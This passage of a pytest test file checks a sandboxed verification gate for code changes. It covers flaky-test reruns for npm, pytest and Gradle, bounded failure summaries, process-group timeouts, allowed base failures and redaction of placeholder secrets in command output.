        "at file:///tests/a%00.test.ts:1:1",
        "FAILED tests/a\x00.py::test_one",
    ],
    ids=["test-at", "cross", "file-url", "pytest"],
)
def test_parse_failed_test_files_skips_a_path_with_a_nul_byte(tmp_path: Path, line: str) -> None:
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "test_x.py").write_text("x\n")
    output = f"{line}\nFAILED tests/test_x.py::test_one\n"
    assert parse_failed_test_files(output, tmp_path) == ("tests/test_x.py",)


@pytest.fixture
def fake_sandbox(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[Path]:
    log = tmp_path / "sandbox-calls.log"
    stub = tmp_path / "bin" / "sandbox-exec"
    stub.parent.mkdir()
    write_stub(
        stub,
        '[ "$1" = "-f" ] && [ "$3" = "--" ] || exit 99\n'
        f"printf '%s\\t%s\\n' \"$2\" \"$TMPDIR\" >> '{log}'\n"
        "shift 3\n"
        'exec "$@"\n',
    )
    monkeypatch.setattr(sandbox, "SANDBOX_EXEC", str(stub))
    yield log


def _verification(*commands: tuple[str, ...]) -> VerificationConfig:
    return VerificationConfig(
        tier1_commands=commands,
        protected_paths=(),
        protected_existing_paths=(),
        protected_package_json_keys=(),
        sandbox_allow=("localhost",),
    )


@pytest.fixture
def tier1(tmp_path: Path) -> Path:
    path = tmp_path / "tier1"
    (path / "tests").mkdir(parents=True)
    (path / "tests" / "flaky.test.ts").write_text("x\n")
    return path


def _stub(directory: Path, name: str, body: str) -> Path:
    directory.mkdir(parents=True, exist_ok=True)
    stub = directory / name
    write_stub(stub, f'echo "$@" >> rerun-args.txt\n{body}\n')
    return stub


def _flaky(second_run: str) -> str:
    return (
        f"[ -e first-run ] && {{ {second_run}; }}\n"
        "touch first-run; echo 'not ok 1'; echo '  test at tests/flaky.test.ts:1:65'; exit 1"
    )


@pytest.fixture
def toolbin(tmp_path: Path) -> Path:
    path = tmp_path / "toolbin"
    _stub(path, "npm", _flaky("exit 0"))
    return path


FAIL_ONCE = ("npm", "test")


CARGO_TEST_STDOUT = """
running 2 tests
test tests::adds_nothing ... ok
test tests::adds_two_numbers ... FAILED

failures:

---- tests::adds_two_numbers stdout ----

thread 'tests::adds_two_numbers' (4242) panicked at crates/domain/src/lib.rs:12:9:
assertion `left == right` failed
  left: 5
 right: 4


failures:
    tests::adds_two_numbers

test result: FAILED. 1 passed; 1 failed; 0 ignored; 0 measured; 0 filtered out
"""


def test_run_tier1_happy_path(fake_sandbox: Path, tier1: Path, tmp_path: Path) -> None:
    result = run_tier1(
        tier1,
        _verification(("sh", "-c", "echo typecheck"), ("sh", "-c", "echo ok > out.txt")),
        Path("/opt/homebrew/bin"),
        30,
    )
    assert result.passed
    assert [r.exit_code for r in result.command_results] == [0, 0]
    assert result.command_results[0].stdout == "typecheck\n"
    assert (tier1 / "out.txt").read_text() == "ok\n"
    assert result.rerun_files == ()
    assert result.summary.startswith("Tier 1 PASS")
    profile_s, tmpdir_s = fake_sandbox.read_text().splitlines()[0].split("\t")
    profile, tmpdir = Path(profile_s), Path(tmpdir_s)
    assert profile.name == "profile.sb"
    assert profile.parent.name.startswith("hstack-t1-")
    assert not profile.is_relative_to(tmpdir)
    assert tmpdir.parent == profile.parent
    assert not profile.parent.exists()


def test_run_tier1_flake_rerun_recovers(fake_sandbox: Path, tier1: Path, toolbin: Path) -> None:
    result = run_tier1(tier1, _verification(FAIL_ONCE, ("sh", "-c", "echo next")), toolbin, 30)
    assert result.passed, result.summary
    assert result.rerun_files == ("tests/flaky.test.ts",)
    assert [r.command for r in result.command_results] == [
        FAIL_ONCE,
        FAIL_ONCE,
        ("sh", "-c", "echo next"),
    ]
    assert (tier1 / "rerun-args.txt").read_text() == "test\ntest\n"
    assert "Tier 1 PASS (1 file(s) passed only on 1x flake rerun)" in result.summary
    assert len(fake_sandbox.read_text().splitlines()) == 3
    assert len(set(fake_sandbox.read_text().splitlines())) == 1


def test_run_tier1_flaky_test_does_not_hide_a_coverage_failure(
    fake_sandbox: Path, tier1: Path, toolbin: Path
) -> None:
    (tier1 / "tests" / "test_a.py").write_text("x\n")
    coverage = "ERROR: Coverage failure: total of 61 is less than fail-under=80"
    _stub(
        toolbin,
        "python3",
        "[ -e first-run ] || echo 'FAILED tests/test_a.py::test_one - assert 1 == 2'\n"
        "touch first-run\n"
        f"case \"$*\" in *--cov-fail-under=80*) echo '{coverage}'; exit 1;; esac",
    )
    command = ("python3", "-m", "pytest", "-q", "--cov=app", "--cov-fail-under=80", "tests")
    result = run_tier1(tier1, _verification(command), toolbin, 30)
    assert not result.passed, result.summary
    assert result.rerun_files == ("tests/test_a.py",)
    assert [r.command for r in result.command_results] == [command, command]
    assert coverage in result.summary


def test_run_tier1_flaky_test_does_not_hide_a_lint_failure_in_npm_test(
    fake_sandbox: Path, tier1: Path, toolbin: Path
) -> None:
    _stub(tier1 / "node_modules" / ".bin", "tsx", "exit 0")
    _stub(toolbin, "npm", _flaky("echo 'eslint: 1 problem'; exit 1"))
    result = run_tier1(tier1, _verification(("npm", "test")), toolbin, 30)
    assert not result.passed, result.summary
    assert result.rerun_files == ("tests/flaky.test.ts",)
    assert "eslint: 1 problem" in result.summary


def test_run_tier1_fails_when_rerun_fails(fake_sandbox: Path, tier1: Path, toolbin: Path) -> None:
    _stub(toolbin, "npm", _flaky("echo still broken; exit 1"))
    lint = ("sh", "-c", "echo unused import; exit 1")
    result = run_tier1(tier1, _verification(FAIL_ONCE, lint), toolbin, 30)
    assert not result.passed
    assert result.rerun_files == ("tests/flaky.test.ts",)
    assert [r.command for r in result.command_results] == [FAIL_ONCE, FAIL_ONCE, lint]
    assert result.summary.startswith("Tier 1 FAIL")
    assert "still broken" in result.summary
    assert "unused import" in result.summary


def test_run_tier1_reports_every_red_command(fake_sandbox: Path, tier1: Path) -> None:
    commands = (
        ("sh", "-c", "echo 'Diff in src/lib.rs:3'; exit 1"),
        ("sh", "-c", "echo 'error: unused variable' >&2; exit 101"),
        ("sh", "-c", "echo typecheck ok"),
        ("sh", "-c", "echo 'test tests::adds ... FAILED'; exit 101"),
    )
    result = run_tier1(tier1, _verification(*commands), Path("/x"), 30)
    assert not result.passed
    assert [r.exit_code for r in result.command_results] == [1, 101, 0, 101]
    assert result.summary.startswith("Tier 1 FAIL\n")
    # Each text follows its own stream label. The command line above it shows the text in quotes.
    for shown in (
        "stdout:\nDiff in src/lib.rs:3\n",
        "stderr:\nerror: unused variable\n",
        "stdout:\ntest tests::adds ... FAILED",
    ):
        assert shown in result.summary


def test_run_tier1_long_stderr_does_not_hide_the_failing_test_on_stdout(
    fake_sandbox: Path, tier1: Path, tmp_path: Path
) -> None:
    (tier1 / "stdout.txt").write_text(CARGO_TEST_STDOUT)
    warning = "warning: unused variable: `x`\n --> crates/domain/src/lib.rs:7:9\n"
    rerun = "error: test failed, to rerun pass `-p domain --lib`"
    (tier1 / "stderr.txt").write_text(warning * 60 + rerun + "\n")
    _stub(tmp_path / "rust", "cargo", "cat stdout.txt; cat stderr.txt >&2; exit 101")
    result = run_tier1(tier1, _verification(("cargo", "test")), tmp_path / "rust", 30)
    assert not result.passed
    assert "tests::adds_two_numbers" in result.summary
    assert "assertion `left == right` failed" in result.summary
    assert rerun in result.summary


def test_run_tier1_report_is_bounded_whatever_the_commands_print(
    fake_sandbox: Path, tier1: Path, toolbin: Path
) -> None:
    names = [f"tests/{'n' * 60}{i}.test.ts" for i in range(400)]
    for name in names:
        (tier1 / name).write_text("x\n")
    (tier1 / "failed.txt").write_text("".join(f"\u2716 {name}\n" for name in names))
    _stub(toolbin, "npm", "cat failed.txt; cat failed.txt >&2; exit 1")
    lint = ("sh", "-c", "cat failed.txt; cat failed.txt >&2; exit 1")
    result = run_tier1(tier1, _verification(FAIL_ONCE, lint), toolbin, 30)
    assert not result.passed
    assert len(result.rerun_files) == 400
    assert "and 390 more" in result.summary
    streams, first_ten_names, fixed_lines = 2 * 2 * 2000, 10 * 80, 1000
    assert len(result.summary) < streams + first_ten_names + fixed_lines


def test_run_tier1_fails_without_parsable_files(fake_sandbox: Path, tier1: Path) -> None:
    result = run_tier1(tier1, _verification(("npm", "test")), Path("/x"), 30)
    assert not result.passed
    assert result.rerun_files == ()
    assert len(result.command_results) == 1
    assert result.command_results[0].exit_code not in (0, None)


MAKE_SECRET = "s=$(printf 'Zq9%.0s' $(seq 200)); "
FILLER = "printf 'x%.0s' $(seq 1900)"


@pytest.mark.parametrize(
    "script",
    [
        f"{MAKE_SECRET}printf 'token=%s\\n' \"$s\"; {FILLER}; exit 1",
        f"{MAKE_SECRET}printf 'token=%s\\n' \"$s\" >&2; {FILLER} >&2; exit 1",
        f"{MAKE_SECRET}printf 'token=%s\\n' \"$s\" | tee /dev/stderr; {FILLER} | tee /dev/stderr; "
        "exit 1",
        f"{MAKE_SECRET}printf '{{\"api_key\": {{\"access\": \"%s\"}}, \"n\": 1}}' \"$s\"; exit 1",
        f"{MAKE_SECRET}printf 'password=%s' \"$s\"; exit 1",
    ],
    ids=["cut-in-stdout", "cut-in-stderr", "cut-in-both", "nested-json", "short-output"],
)
def test_run_tier1_redacts_secrets_before_cutting_the_tail(
    fake_sandbox: Path, tier1: Path, script: str
) -> None:
    result = run_tier1(tier1, _verification(("sh", "-c", script)), Path("/x"), 30)
    assert not result.passed
    assert "no flake rerun possible" in result.summary
    assert "Zq9Zq9" not in result.summary
    assert "[REDACTED]" in result.summary


def test_run_tier1_redacts_cut_secret_on_failed_flake_rerun(
    fake_sandbox: Path, tier1: Path, toolbin: Path
) -> None:
    token = "ghp_FlakeRerunSecretToken0123456789abcd"
    padding = "y" * (2000 - 12)
    _stub(toolbin, "npm", _flaky(f"printf '%s %s' '{token}' '{padding}' >&2; exit 1"))
    result = run_tier1(tier1, _verification(FAIL_ONCE), toolbin, 30)
    assert not result.passed
    assert "flake rerun failed" in result.summary
    assert token[-12:] not in result.summary
    assert "[REDACTED]" in result.summary


def test_run_tier1_redacts_secrets_in_the_command_line(fake_sandbox: Path, tier1: Path) -> None:
    command = ("sh", "-c", "exit 1", "--token=" + "Zq9" * 200)
    result = run_tier1(tier1, _verification(command), Path("/x"), 30)
    assert not result.passed
    assert "Zq9Zq9" not in result.summary
    assert "--token=[REDACTED]" in result.summary


NON_TEST_COMMANDS = [
    ("npm", "run", "typecheck"),
    ("npm", "run", "lint"),
    ("tsc", "--noEmit"),
    ("ruff", "check"),
    ("mypy", "--strict"),
    ("tsx", "scripts/build.ts"),
    ("node", "scripts/check.mjs"),
    ("sh", "-c", "exit 1"),
]


@pytest.mark.parametrize("command", NON_TEST_COMMANDS, ids=lambda c: " ".join(c))
def test_run_tier1_never_reruns_non_test_commands(
    fake_sandbox: Path, tier1: Path, tmp_path: Path, command: tuple[str, ...]
) -> None:
    toolbin = tmp_path / "nontest"
    failing = (
        f"echo 'error TS2322 at file://{tier1.resolve()}/tests/flaky.test.ts:1:1'; "
        "echo '  test at tests/flaky.test.ts:1:1'; exit 2"
    )
    _stub(toolbin, command[0], failing)
    if command[0] == "sh":
        command = ("sh", "-c", failing)
    result = run_tier1(tier1, _verification(command), toolbin, 30)
    assert not result.passed
    assert result.rerun_files == ()
    assert len(result.command_results) == 1
    assert "no flake rerun possible" in result.summary


@pytest.mark.parametrize(
    "command",
    [
        ("npm", "run", "test"),
        ("npm", "run", "test:unit"),
        ("tsx", "--test", "tests/"),
        ("node", "--test"),
        ("pytest", "-q"),
        ("python3", "-m", "pytest"),
    ],
    ids=" ".join,
)
def test_run_tier1_reruns_recognized_test_commands(
    fake_sandbox: Path, tier1: Path, toolbin: Path, command: tuple[str, ...]
) -> None:
    _stub(toolbin, command[0], _flaky("exit 0"))
    result = run_tier1(tier1, _verification(command), toolbin, 30)
    assert result.passed, result.summary
    assert [r.command for r in result.command_results] == [command, command]


def _wait_dead(pid: int) -> bool:
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline:
        state = subprocess.run(
            ["ps", "-o", "stat=", "-p", str(pid)], capture_output=True, text=True
        ).stdout.strip()
        if not state or state.startswith("Z"):
            return True
        time.sleep(0.05)
    return False


def _tier1_timeout(tier1: Path, toolbin: Path, reached: Path) -> Tier1Result:
    """Raise the limit until the stub wrote `reached`, so a slow start is not the timeout.

    A stub sleeps for the seconds in `late.txt`, so a limit that is applied far too long shows.
    """
    never = ("sh", "-c", "touch never.txt")
    for limit_s in (1, 8, 64):
        (tier1 / "first-run").unlink(missing_ok=True)
        (tier1 / "late.txt").write_text(str(30 * limit_s))
        result = run_tier1(tier1, _verification(FAIL_ONCE, never), toolbin, limit_s)
        if reached.exists():
            break
    return result


def test_run_tier1_timeout_kills_process_group(
    fake_sandbox: Path, tier1: Path, toolbin: Path
) -> None:
    script = """echo '  test at tests/flaky.test.ts:1:1'
(sleep "$(cat late.txt)"; touch outlived.txt) &
echo $! > bg.tmp; mv bg.tmp bg.pid
wait"""
    _stub(toolbin, "npm", script)
    result = _tier1_timeout(tier1, toolbin, tier1 / "bg.pid")
    assert not (tier1 / "outlived.txt").exists()
    assert not (tier1 / "never.txt").exists()
    assert not result.passed
    (only,) = result.command_results
    assert only.timed_out
    assert only.exit_code is None
    assert "test at tests/flaky.test.ts" in only.stdout
    assert result.rerun_files == ()
    assert "timed out" in result.summary
    assert _wait_dead(int((tier1 / "bg.pid").read_text()))


def test_a_command_outlives_many_beats_and_its_lost_record_but_not_its_time_limit(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(gates, "HEARTBEAT_S", 0.05)
    record = tmp_path / "runs" / "run-1" / "command.child"
    env = {"PATH": "/usr/bin:/bin"}
    with run_scratch(tmp_path, "run-1"):
        lose_it = f"while ! rm '{record}'; do sleep 0.01; done 2> /dev/null"
        script = f"{lose_it}; sleep 0.5; echo done"
        done = run_process_group(["/bin/sh", "-c", script], tmp_path, env, 30)
        late = run_process_group(["/bin/sh", "-c", "sleep 60"], tmp_path, env, 0.5)
    assert (done.exit_code, done.stdout) == (0, b"done\n")
    assert late.timed_out
    assert late.duration_s < 15


def test_run_tier1_timeout_of_the_flake_rerun_ends_tier1(
    fake_sandbox: Path, tier1: Path, toolbin: Path
) -> None:
    _stub(toolbin, "npm", _flaky('touch rerun.txt; sleep "$(cat late.txt)"'))
    result = _tier1_timeout(tier1, toolbin, tier1 / "rerun.txt")
    assert not result.passed
    assert [r.timed_out for r in result.command_results] == [False, True]
    assert not (tier1 / "never.txt").exists()


def test_run_tier1_kills_a_lingering_child_when_its_command_exits_0(
    fake_sandbox: Path, tier1: Path
) -> None:
    script = "sleep 30 >/dev/null 2>&1 & echo $! > bg.pid"
    result = run_tier1(tier1, _verification(("sh", "-c", script)), Path("/usr/bin"), 60)
    assert result.passed, result.summary
    assert _wait_dead(int((tier1 / "bg.pid").read_text()))


def test_run_sandboxed_command_passes_profile_and_env(
    fake_sandbox: Path, tmp_path: Path
) -> None:
    profile = tmp_path / "p.sb"
    result = run_sandboxed_command(
        ("sh", "-c", 'printf "%s|%s" "$CI" "${GH_TOKEN-unset}"; printf err >&2; exit 3'),
        tmp_path,
        profile,
        {"PATH": "/usr/bin:/bin", "CI": "1", "TMPDIR": str(tmp_path)},
        30,
    )
    assert (result.exit_code, result.stdout, result.stderr, result.timed_out) == (
        3,
        "1|unset",
        "err",
        False,
    )
    assert result.command[0] == "sh"
    assert fake_sandbox.read_text().split("\t")[0] == str(profile)


def test_run_tier1_allowed_failure_first_still_runs_later_commands(
    fake_sandbox: Path, tier1: Path
) -> None:
    first = ("sh", "-c", "echo lint failed >&2; exit 1")
    second = ("sh", "-c", "echo later ok > later.txt")
    result = run_tier1(
        tier1,
        _verification(first, second),
        Path("/opt/homebrew/bin"),
        30,
        allowed_failures=(first,),
    )
    assert result.passed is True
    assert (tier1 / "later.txt").read_text() == "later ok\n"
    assert [r.exit_code for r in result.command_results] == [1, 0]
    assert result.allowed_failures == (
        AllowedBaseFailure("sh -c 'echo lint failed >&2; exit 1'", "lint failed"),
    )
    assert "Tier 1 PASS (1 allowed base failure)" in result.summary
    assert "lint failed" in result.summary


def test_run_tier1_allowed_command_passing_records_no_allowed_failure(
    fake_sandbox: Path, tier1: Path
) -> None:
    cmd = ("sh", "-c", "echo flake passed")
    result = run_tier1(
        tier1,
        _verification(cmd),
        Path("/opt/homebrew/bin"),
        30,
        allowed_failures=(cmd,),
    )
    assert result.passed is True
    assert result.allowed_failures == ()
    assert result.summary.startswith("Tier 1 PASS\n")


def test_run_tier1_allowed_failure_still_fails_when_later_unlisted_command_fails(
    fake_sandbox: Path, tier1: Path
) -> None:
    first = ("sh", "-c", "echo allowed boom; exit 1")
    second = ("sh", "-c", "echo unlisted boom; exit 2")
    result = run_tier1(
        tier1,
        _verification(first, second),
        Path("/opt/homebrew/bin"),
        30,
        allowed_failures=(first,),
    )
    assert result.passed is False
    assert [r.exit_code for r in result.command_results] == [1, 2]
    assert result.allowed_failures == (
        AllowedBaseFailure("sh -c 'echo allowed boom; exit 1'", "allowed boom"),
    )
    assert "Tier 1 FAIL (1 allowed base failure)" in result.summary


def test_run_tier1_allowed_failure_skips_flake_rerun_and_runs_next_command(
    fake_sandbox: Path, tier1: Path, toolbin: Path
) -> None:
    after = ("sh", "-c", "echo after > ran.txt")
    result = run_tier1(
        tier1,
        _verification(FAIL_ONCE, after),
        toolbin,
        30,
        allowed_failures=(FAIL_ONCE,),
    )
    assert result.passed is True
    assert result.rerun_files == ()
    assert [r.command for r in result.command_results] == [FAIL_ONCE, after]
    assert (tier1 / "ran.txt").read_text() == "after\n"
    assert len(result.allowed_failures) == 1
    assert result.allowed_failures[0].command == "npm test"
    assert "not ok 1" in result.allowed_failures[0].output_tail


def test_run_tier1_allowed_failure_redacts_secrets_in_command_and_tail(
    fake_sandbox: Path, tier1: Path
) -> None:
    token = "ghp_BaseFailureSecret0123456789abcdef"
    padding = "z" * (2000 - 12)
    command = ("sh", "-c", f"printf '%s %s' '{token}' '{padding}' >&2; exit 1", f"--token={token}")
    result = run_tier1(
        tier1,
        _verification(command),
        Path("/opt/homebrew/bin"),
        30,
        allowed_failures=(command,),
    )
    assert result.passed is True
    (failure,) = result.allowed_failures
    assert token[-12:] not in failure.command
    assert token[-12:] not in failure.output_tail
    assert token[-12:] not in result.summary
    assert "[REDACTED]" in failure.command
    assert "[REDACTED]" in failure.output_tail


def test_run_sandboxed_command_replaces_invalid_utf8(fake_sandbox: Path, tmp_path: Path) -> None:
    result = run_sandboxed_command(
        ("sh", "-c", "printf '\\377ok'"), tmp_path, tmp_path / "p", {"PATH": "/usr/bin:/bin"}, 30
    )
    assert result.stdout == "\ufffdok"


def test_tier1_env_expands_templates_and_keeps_factory_keys(tmp_path: Path) -> None:
    templates = (
        ("GRADLE_USER_HOME", "{home}/.gradle"),
        ("JAVA_TOOL_OPTIONS", "-Duser.home={home} -Djava.io.tmpdir={tmp}"),
        ("HOME", "/elsewhere"),
    )
    env = build_tier1_env(Path("/usr/bin"), tmp_path, templates)
    tmp = tmp_path.resolve()
    assert set(env) == TIER1_ENV_KEYS | {"GRADLE_USER_HOME", "JAVA_TOOL_OPTIONS"}
    assert env["GRADLE_USER_HOME"] == f"{tmp}/home/.gradle"
    assert env["JAVA_TOOL_OPTIONS"] == f"-Duser.home={tmp}/home -Djava.io.tmpdir={tmp}"
    assert env["HOME"] == f"{tmp}/home"


def test_run_tier1_uses_the_given_tmp_dir_and_env_templates(
    fake_sandbox: Path, tier1: Path, tmp_path: Path
) -> None:
    tmp = tmp_path / "scratch" / "tmp"
    (tmp / "home" / ".gradle").mkdir(parents=True)
    (tmp / "home" / ".gradle" / "marker").write_text("cached\n")
    check = ("sh", "-c", 'cat "$GRADLE_USER_HOME/marker"; echo new > "$GRADLE_USER_HOME/out"')
    result = run_tier1(
        tier1,
        _verification(check),
        Path("/usr/bin"),
        30,
        env_templates=(("GRADLE_USER_HOME", "{home}/.gradle"),),
        tmp_dir=tmp,
    )
    assert result.passed, result.summary
    assert result.command_results[0].stdout == "cached\n"
    assert (tmp / "home" / ".gradle" / "out").read_text() == "new\n"
    profile_s, tmpdir_s = fake_sandbox.read_text().splitlines()[0].split("\t")
    assert tmpdir_s == str(tmp.resolve())
    assert not Path(profile_s).is_relative_to(tmp_path / "scratch")


GRADLE_TEST_FAILURE = """\
> Task :core:compileTestKotlin
w: file://{root}/core/src/test/kotlin/com/example/cargo/ShipmentRepositoryTest.kt:12:5 Deprecated.

> Task :core:testDebugUnitTest

ShipmentRepositoryTest > reloadsAfterSync FAILED
    java.lang.AssertionError at ShipmentRepositoryTest.kt:41

ManifestBuilderTest > classMethod FAILED
    java.lang.IllegalStateException at ManifestBuilderTest.kt:18

5 tests completed, 2 failed

> Task :core:testDebugUnitTest FAILED

FAILURE: Build failed with an exception.

* What went wrong:
Execution failed for task ':core:testDebugUnitTest'.
> There were failing tests. See the report at: file://{root}/core/build/reports/tests/testDebugUnitTest/index.html

* Try:
> Run with --scan to get full insights from a Build Scan (powered by Develocity).

BUILD FAILED in 14s
"""

GRADLE_TWO_FAILURES = """\
FAILURE: Build completed with 2 failures.

1: Task failed with an exception.
-----------
* What went wrong:
Execution failed for task ':core:testDebugUnitTest'.
> There were failing tests. See the report at: file://{root}/core/build/reports/tests/testDebugUnitTest/index.html

* Try:
> Run with --scan to get full insights from a Build Scan (powered by Develocity).
==============================================================================

2: Task failed with an exception.
-----------
* What went wrong:
Execution failed for task '{second}'.
> {cause}

* Try:
> Run with --scan to get full insights from a Build Scan (powered by Develocity).
==============================================================================

BUILD FAILED in 21s
"""

CORE_RESULTS = "core/build/test-results/testDebugUnitTest"
SHIPMENT = "com.example.cargo.ShipmentRepositoryTest"
MANIFEST = "com.example.cargo.ManifestBuilderTest"
ROUTE = "com.example.cargo.RoutePlannerTest"
LABEL = "com.example.labels.LabelFormatterTest"


def _junit(failed: bool, name: str) -> str:
    case = '<testcase name="reloadsAfterSync" classname="{0}" time="0.2">{1}</testcase>'
    failure = '<failure message="boom" type="java.lang.AssertionError">trace</failure>'
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        f'<testsuite name="{name}" tests="2" skipped="0" failures="{int(failed)}" errors="0">\n'
        f"  {case.format(name, failure if failed else '')}\n"
        f'  <testcase name="keepsOrder" classname="{name}" time="0.1"/>\n'
        "  <system-out><![CDATA[]]></system-out>\n"
        "</testsuite>\n"
    )


def _gradle_project(tier1: Path, tmp_path: Path, output: str, reports: dict[str, bool]) -> Path:
    fixtures = tmp_path / "gradle-fixtures"
    fixtures.mkdir()
    for rel, failed in reports.items():
        name = PurePosixPath(rel).name.removeprefix("TEST-").removesuffix(".xml")
        (fixtures / rel.replace("/", "__")).write_text(_junit(failed, name))
    (fixtures / "output.txt").write_text(output.format(root=tier1.resolve()))
    source = tier1 / "core/src/test/kotlin/com/example/cargo/ShipmentRepositoryTest.kt"
    source.parent.mkdir(parents=True)
    source.write_text("class ShipmentRepositoryTest\n")
    copies = "".join(
        f'mkdir -p "{PurePosixPath(rel).parent}"; cp "{fixtures / rel.replace("/", "__")}" {rel}\n'
        for rel in reports
    )
    return _stub(
        tier1,
        "gradlew",
        "[ -e .gradle-ran ] && exit 0; touch .gradle-ran\n"
        f'{copies}cat "{fixtures}/output.txt"; exit 1',
    )


def test_parse_gradle_failure_returns_the_failing_class_reports(
    tier1: Path, tmp_path: Path
) -> None:
    _gradle_project(
        tier1,
        tmp_path,
        GRADLE_TEST_FAILURE,
        {
            f"{CORE_RESULTS}/TEST-{SHIPMENT}.xml": True,
            f"{CORE_RESULTS}/TEST-{MANIFEST}.xml": True,
            f"{CORE_RESULTS}/TEST-{ROUTE}.xml": False,
        },
    )
    subprocess.run(["./gradlew"], cwd=tier1, capture_output=True, check=False)
    output = GRADLE_TEST_FAILURE.format(root=tier1.resolve())
    assert parse_failed_test_files(output, tier1) == (
        f"{CORE_RESULTS}/TEST-{MANIFEST}.xml",
        f"{CORE_RESULTS}/TEST-{SHIPMENT}.xml",
    )


@pytest.mark.parametrize(
    "report",
    [
        "<testsuite>",
        '<?xml version="1.0" encoding="nope-8"?><testsuite/>',
        '<?xml version="1.0" encoding="gbk"?><testsuite/>',
        '<?xml version="1.0" encoding="undefined"?><testsuite/>',
    ],
    ids=["broken-xml", "unknown-encoding", "multi-byte-encoding", "encoding-that-always-fails"],
)
def test_a_gradle_report_that_cannot_be_read_counts_as_failed(tier1: Path, report: str) -> None:
    results = tier1 / CORE_RESULTS
    results.mkdir(parents=True)
    (results / f"TEST-{SHIPMENT}.xml").write_text(report)
    (results / f"TEST-{ROUTE}.xml").write_text(_junit(False, ROUTE))
    output = GRADLE_TEST_FAILURE.format(root=tier1.resolve())
    assert parse_failed_test_files(output, tier1) == (f"{CORE_RESULTS}/TEST-{SHIPMENT}.xml",)


@pytest.mark.parametrize(
    "command",
    [
        ("./gradlew", "--offline", ":core:testDebugUnitTest", ":app:assembleDebug"),
        ("./gradlew", "test"),
        ("./gradlew", "--fail-fast", ":core:testDebugUnitTest"),
        ("./gradlew", ":core:testDebugUnitTest", "--tests", SHIPMENT),
    ],
    ids=["named-task", "aggregate-task", "fail-fast", "already-filtered"],
)
def test_run_tier1_reruns_the_gradle_command_when_a_test_class_failed(
    fake_sandbox: Path, tier1: Path, tmp_path: Path, command: tuple[str, ...]
) -> None:
    _gradle_project(
        tier1,
        tmp_path,
        GRADLE_TEST_FAILURE,
        {f"{CORE_RESULTS}/TEST-{SHIPMENT}.xml": True, f"{CORE_RESULTS}/TEST-{ROUTE}.xml": False},
    )
    result = run_tier1(tier1, _verification(command), Path("/usr/bin"), 30)
    assert result.passed, result.summary
    assert result.rerun_files == (f"{CORE_RESULTS}/TEST-{SHIPMENT}.xml",)
    assert [r.command for r in result.command_results] == [command, command]
    assert "1 file(s) passed only on 1x flake rerun" in result.summary


def test_run_tier1_reruns_gradle_when_every_failed_task_is_a_test_task(
    fake_sandbox: Path, tier1: Path, tmp_path: Path
) -> None:
    output = GRADLE_TWO_FAILURES.replace(
        "'{second}'", "':feature:labels:test' (registered by plugin 'com.example.labels')"
    ).replace("{cause}", "There were failing tests. See the report at: file:///x/index.html")
    reports = {
        f"{CORE_RESULTS}/TEST-{SHIPMENT}.xml": True,
        f"feature/labels/build/test-results/test/TEST-{LABEL}.xml": True,
    }
    _gradle_project(tier1, tmp_path, output, reports)
    command = ("./gradlew", "--continue", ":core:testDebugUnitTest", ":feature:labels:test")
    result = run_tier1(tier1, _verification(command), Path("/usr/bin"), 30)
    assert result.passed, result.summary
    assert result.rerun_files == tuple(reports)
    assert [r.command for r in result.command_results] == [command, command]


@pytest.mark.parametrize(
    ("second", "cause", "command", "shipment_failed"),
    [
        (
            ":app:compileDebugKotlin",
            "Compilation error. See log for more details",
            ("./gradlew", "--continue", ":core:testDebugUnitTest", ":app:compileDebugKotlin"),
            True,
        ),
        (
            ":core:testDebugUnitTest",
            "Process 'Gradle Test Executor 3' finished with non-zero exit value 137",
            ("./gradlew", ":core:testDebugUnitTest"),
            True,
        ),
        (None, None, ("./gradlew", ":core:testDebugUnitTest"), False),
    ],
    ids=["other-task-failed", "test-jvm-crashed", "no-failed-xml"],
)
def test_run_tier1_refuses_unsafe_gradle_reruns(
    fake_sandbox: Path,
    tier1: Path,
    tmp_path: Path,
    second: str | None,
    cause: str | None,
    command: tuple[str, ...],
    shipment_failed: bool,
) -> None:
    output = (
        GRADLE_TEST_FAILURE
        if second is None or cause is None
        else GRADLE_TWO_FAILURES.replace("{second}", second).replace("{cause}", cause)
    )
    reports = {f"{CORE_RESULTS}/TEST-{SHIPMENT}.xml": shipment_failed}
    _gradle_project(tier1, tmp_path, output, reports)
    result = run_tier1(tier1, _verification(command), Path("/usr/bin"), 30)
    assert not result.passed
    assert len(result.command_results) == 1
    assert "no flake rerun possible" in result.summary


def test_run_tier1_does_not_rerun_gradle_without_a_failure_report(
    fake_sandbox: Path, tier1: Path, tmp_path: Path
) -> None:
    warning_only = GRADLE_TEST_FAILURE.partition("FAILURE: ")[0]
    reports = {f"{CORE_RESULTS}/TEST-{SHIPMENT}.xml": True}
    _gradle_project(tier1, tmp_path, warning_only, reports)
    command = ("./gradlew", ":core:testDebugUnitTest")
    result = run_tier1(tier1, _verification(command), Path("/usr/bin"), 30)
    assert not result.passed
    assert len(result.command_results) == 1
    assert "no flake rerun possible" in result.summary
